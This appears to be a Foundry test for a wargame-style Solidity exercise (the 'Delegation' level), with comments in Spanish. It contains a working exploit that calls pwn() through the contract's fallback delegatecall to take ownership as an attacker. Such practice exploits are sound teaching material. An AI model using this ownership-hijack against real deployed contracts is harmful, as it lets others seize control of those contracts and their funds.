// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/levels/Delegation.sol";

contract DelegationTest is Test {
    Delegation level;
    address attacker = makeAddr("attacker");

    function setUp() public {
        Delegate delegate = new Delegate(address(this));
        level = new Delegation(address(delegate)); // owner = este contrato
    }

    function test_Exploit() public {
        // Enviar el selector de pwn() -> cae en el fallback -> delegatecall -> owner = msg.sender
        vm.prank(attacker);
        (bool ok,) = address(level).call(abi.encodeWithSignature("pwn()"));
        require(ok, "call failed");
        assertEq(level.owner(), attacker, "no somos owner");
    }
}
